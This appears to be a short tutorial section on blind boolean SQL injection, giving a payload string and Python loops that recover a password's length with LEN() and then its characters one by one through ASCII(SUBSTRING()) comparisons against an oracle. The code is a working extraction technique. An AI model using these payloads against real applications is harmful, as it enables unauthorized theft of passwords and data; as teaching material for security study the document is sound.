# Extracting Data

## 1. Finding the Length

With a working oracle(q), recover the length of the target value using LEN().

```python
length = 0
while not oracle(f"LEN(password)={length}"):
    length += 1
print(f"[*] Password length = {length}")
```

---

## 2. Dumping Characters

Pull one character at a time with SUBSTRING(expression, start, length) and compare its ASCII() value. Printable ASCII is 32-126.

```sql
maria' AND ASCII(SUBSTRING(password,1,1))=57-- -    -- is char 1 == '9' (57)?
```

```python
print("[*] Password = ", end='')
for i in range(1, length + 1):              # SQL positions start at 1
    for c in range(32, 127):                # printable ASCII only
        if oracle(f"ASCII(SUBSTRING(password,{i},1))={c}"):
            print(chr(c), end=''); sys.stdout.flush()
print()
```

This naive loop works but is slow (up to 95 requests per character). See optimizing.md for bisection and SQL-Anding.
